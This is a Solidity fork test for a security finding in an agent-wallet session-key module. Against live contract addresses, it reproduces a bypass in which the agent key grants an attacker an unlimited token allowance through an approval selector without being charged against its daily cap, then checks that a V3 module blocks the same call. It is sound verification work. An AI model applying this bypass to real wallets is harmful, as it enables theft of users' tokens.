// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {PolypadSessionKeyModuleV2, EnumOperationV2} from "../../../src/agent-wallet/PolypadSessionKeyModuleV2.sol";
import {PolypadSessionKeyModuleV3, EnumOperationV3} from "../../../src/agent-wallet/PolypadSessionKeyModuleV3.sol";

interface IERC20Fork {
    function allowance(address, address) external view returns (uint256);
}

interface ISafeFork {
    function enableModule(address module) external;
    function isModuleEnabled(address module) external view returns (bool);
}

/// @notice Fork port of polydash-security poc/test/SessionKeyBypass.t.sol
///         against the LIVE Robinhood Chain contracts (read-only fork, no
///         broadcast). Part 1 reproduces H1 on the deployed V2 module; part
///         2 deploys V3 inside the fork, migrates the same wallet with
///         pranked Safe calls (simulating the owner's Safe transaction)
///         and shows the same call reverts.
///         Skipped unless FORK_RPC is set:
///         FORK_RPC=https://rpc.mainnet.chain.robinhood.com FOUNDRY_PROFILE=fork \
///           forge test --match-contract SessionKeyV3BypassFork -vv
contract SessionKeyV3BypassFork is Test {
    address constant MOD_V2 = 0xB8A927dfd18D87f5a041706b14424CBBA59Db270; // live PolypadSessionKeyModuleV2
    address constant W = 0xE36AF524B15AD3e6F321EC76B1f7cBd52e7c5FB1; // live V2 agent wallet (PoC subject)
    address constant AGENT = 0x7B907f99F9b0Ad311864970C4c3AB9473aeD577c; // its agent key
    address constant USDG = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168;
    address attacker = address(0xBEEF);

    function _fork() internal returns (bool) {
        string memory rpc = vm.envOr("FORK_RPC", string(""));
        if (bytes(rpc).length == 0) return false;
        vm.createSelectFork(rpc);
        return true;
    }

    function test_fork_V2_bypass_then_V3_blocks() public {
        if (!_fork()) return;
        PolypadSessionKeyModuleV2 v2 = PolypadSessionKeyModuleV2(MOD_V2);
        uint256 cap = v2.getTokenCaps(W, AGENT, USDG).daily;
        emit log_named_uint("live daily cap (USDG raw)", cap);

        // ---- Part 1: live V2 ----
        uint256 snap = vm.snapshotState();
        vm.prank(W);
        v2.setAllowedTarget(W, USDG, true);
        vm.prank(AGENT);
        v2.execute(W, USDG, 0, abi.encodeWithSelector(bytes4(0xd73dd623), attacker, 1e30), EnumOperationV2.Call);
        assertEq(IERC20Fork(USDG).allowance(W, attacker), 1e30, "V2: allowance granted");
        assertEq(v2.spentDaily(W, AGENT, USDG, block.timestamp / 1 days), 0, "V2: nothing charged");
        vm.revertToState(snap);

        // ---- Part 2: V3 on the same wallet ----
        PolypadSessionKeyModuleV3 v3 = new PolypadSessionKeyModuleV3();
        PolypadSessionKeyModuleV2.KeyPolicy memory p = v2.getPolicy(W, AGENT);
        vm.startPrank(W);
        ISafeFork(W).enableModule(address(v3));
        v3.setKeyPolicy(W, AGENT, p.expiry, p.startHour, p.endHour);
        v3.setTokenCaps(W, AGENT, USDG, PolypadSessionKeyModuleV3.DailyCap(cap));
        v3.setAllowedTarget(W, USDG, true);
        vm.stopPrank();
        assertTrue(ISafeFork(W).isModuleEnabled(address(v3)));

        vm.prank(AGENT);
        vm.expectRevert(
            abi.encodeWithSelector(PolypadSessionKeyModuleV3.SelectorForbidden.selector, bytes4(0xd73dd623))
        );
        v3.execute(W, USDG, 0, abi.encodeWithSelector(bytes4(0xd73dd623), attacker, 1e30), EnumOperationV3.Call);
        assertEq(IERC20Fork(USDG).allowance(W, attacker), 0, "V3: no allowance");
    }
}
